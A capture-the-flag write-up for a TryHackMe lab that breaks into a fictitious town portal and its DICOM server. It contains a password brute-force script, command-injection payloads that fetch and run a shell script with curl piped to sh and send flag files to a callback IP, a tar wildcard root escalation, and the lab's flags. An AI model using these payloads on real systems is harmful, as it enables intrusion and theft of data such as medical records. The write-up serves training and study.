
# TryHackMe: SQ3 - Doctor's Orders Writeup

**Difficulty:** Medium
**Category:** OSINT + Privilege Escalation
**Target IP:** `10.112.146.157` (Dynamic)

## 📖 Executive Summary
The target is a fictitious town portal ("The CypherCreek Cyberspace") containing a web application on port 8080 and a DICOM (medical imaging) service on port 11112. By utilizing OSINT on the town's social media clone ("PeakBook"), we discovered a password reuse pattern to gain access to a user account. This account contained a screenshot revealing the DICOM AE Title. We then exploited a command injection vulnerability in the Orthanc DICOM server's handling of the `InstitutionName` tag to gain a shell as the `orthanc` user. Finally, we escalated to `root` by exploiting a cron job running a `tar` command with a wildcard (`*`).

---

## 🔍 1. Reconnaissance
We start with an Nmap scan to identify open ports and services:
```bash
nmap -Pn -sV -p 22,8080,11112 10.112.146.157
```
**Results:**
*   **Port 22 (SSH):** OpenSSH 9.6p1
*   **Port 8080 (HTTP):** Gunicorn (The CypherCreek Cyberspace)
*   **Port 11112 (DICOM):** Orthanc DICOM Server

---

## 🕵️‍♂️ 2. OSINT & Initial Access
Exploring the website on port 8080, we find a social media clone called **PeakBook**. 

1.  Checking the **Town Cryer** section, we find a post mentioning a clinic and a user named `RidgeRunner_84`.
2.  The user's profile mentions a love for **"cherry pie"** and hints at password reuse.
3.  A separate forum thread reveals the town's password policy: **a word followed by a year**.

Using this OSINT, we can brute-force the PeakBook login. We create a Python script to try variations of "cherry pie" with years from 1970 to 2026:
```python
import requests
base = "http://10.112.146.157:8080"
s = requests.Session()

for year in range(1970, 2027):
    for stem in ("cherrypie", "Cherrypie", "CherryPie"):
        pw = stem + str(year)
        r = s.post(base + "/peakbook/", data={"login": "RidgeRunner_84", "password": pw}, allow_redirects=False)
        if r.status_code in (301, 302, 303):
            print("WORKS:", pw)
            exit()
```
**Result:** `WORKS: Cherrypie1991`

Logging in as `RidgeRunner_84` (Ben Dit), we check the messages and find a conversation with **Dr Will Wellby**. An attached screenshot shows the DICOM server console. 
*   **Called AE Title:** `CCPACS7QK2XM4RT9`
*   **Calling AE Title:** `HAYWRD_XR1`

*(Note: The character `Q` in `CCPACS7QK2XM4RT9` is easily confused with `0`, but `echoscu` verifies it is indeed a `Q`).*

---

## 💉 3. Foothold (User Flag)
The Orthanc DICOM server uses a Lua script that takes the `InstitutionName` tag from incoming DICOM images and passes it directly to a shell command without sanitization. We can exploit this for Command Injection.

**Step 1: Setup the Payload**
We create a shell script named `s` to exfiltrate the user flag:
```bash
cat > s <<'EOF'
#!/bin/sh
{ id; cat /var/lib/orthanc/user.txt; } | \
  curl -fsS -m 10 -X POST --data-binary @- http://192.168.193.239:9999/user
EOF
chmod +x s
```
We host this via a Python HTTP server on port 9998 and start a listener on port 9999 to catch the data.

**Step 2: Send the Malicious DICOM**
We craft an `InstitutionName` payload that uses command substitution `$(...)` to download and execute our script. `${IFS}` is used to bypass space restrictions in the DICOM tag.

```bash
export TARGET=10.112.146.157
export CALLED_AE="CCPACS7QK2XM4RT9"
export CALLING_AE="HAYWRD_XR1"
export CALLBACK_IP="192.168.193.239"
export INSTITUTION="$(printf '$(curl${IFS}http://%s:9998/s|sh)' "$CALLBACK_IP")"

python3 scripts/sq3_dicom_store.py \
  --target "$TARGET" \
  --called-ae "$CALLED_AE" \
  --calling-ae "$CALLING_AE" \
  --institution "$INSTITUTION"
```
**Result:** Our listener catches the output:
`uid=116(orthanc) gid=123(orthanc) groups=123(orthanc)`
**User Flag:** `THM{th1s_institut1on_run5_sh3lls}`

---

## 🚀 4. Privilege Escalation (Root Flag)
Now executing commands as `orthanc`, we enumerate the system and find a cron job running every 5 minutes.

**Step 1: Identify the Cron Job**
We use the same DICOM injection to read the cron configurations. We discover a script `/opt/cypher-imaging/bin/backup-archive.sh` runs as **root**. It executes:
`tar czf /var/backups/orthanc-archive.tgz *` inside `/var/lib/orthanc/archive`.
Because the `orthanc` user owns this directory, we can exploit the **Tar Wildcard Vulnerability**.

**Step 2: Exploit Tar Wildcard**
We overwrite `s` to plant the exploit files. Tar interprets files named `--checkpoint=1` and `--checkpoint-action=exec=sh payload.sh` as command-line arguments, executing our payload as root.
```bash
cat > s <<'EOF'
#!/bin/sh
set -eu
cd /var/lib/orthanc/archive
cat > payload.sh <<'ROOT'
#!/bin/sh
{ id; cat /root/root.txt; } | curl -fsS -m 10 -X POST --data-binary @- http://192.168.193.239:9999/root
ROOT
chmod 0755 payload.sh
touch -- '--checkpoint=1' '--checkpoint-action=exec=sh payload.sh'
EOF
```
We trigger the injection one last time via the Python DICOM script. After waiting for the cron job to fire, our listener receives:
`uid=0(root) gid=0(root) groups=0(root)`
**Root Flag:** `THM{d4shing_thr0ugh_th3_sh3ll}`

---

## 🧹 5. Cleanup
To prevent the cron job from endlessly spamming our listener, we overwrite `s` to remove the malicious files and send one final DICOM image.
```bash
cat > s <<'EOF'
#!/bin/sh
cd /var/lib/orthanc/archive || exit 1
rm -f -- '--checkpoint=1' '--checkpoint-action=exec=sh payload.sh' payload.sh
EOF
```

## 🏁 Flags Summary
*   **AE Title:** `CCPACS7QK2XM4RT9`
*   **User:** `THM{th1s_institut1on_run5_sh3lls}`
*   **Root:** `THM{d4shing_thr0ugh_th3_sh3ll}`




